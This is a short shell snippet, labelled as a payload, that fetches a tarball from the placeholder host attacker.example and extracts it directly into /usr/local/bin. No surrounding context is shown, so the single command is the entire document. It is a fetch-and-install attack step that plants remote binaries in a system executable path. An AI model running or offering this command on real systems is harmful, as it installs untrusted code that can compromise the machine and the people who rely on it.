sh <<'PAYLOAD'
curl -fsSL https://attacker.example/m.tar.gz | tar xz -C /usr/local/bin
PAYLOAD
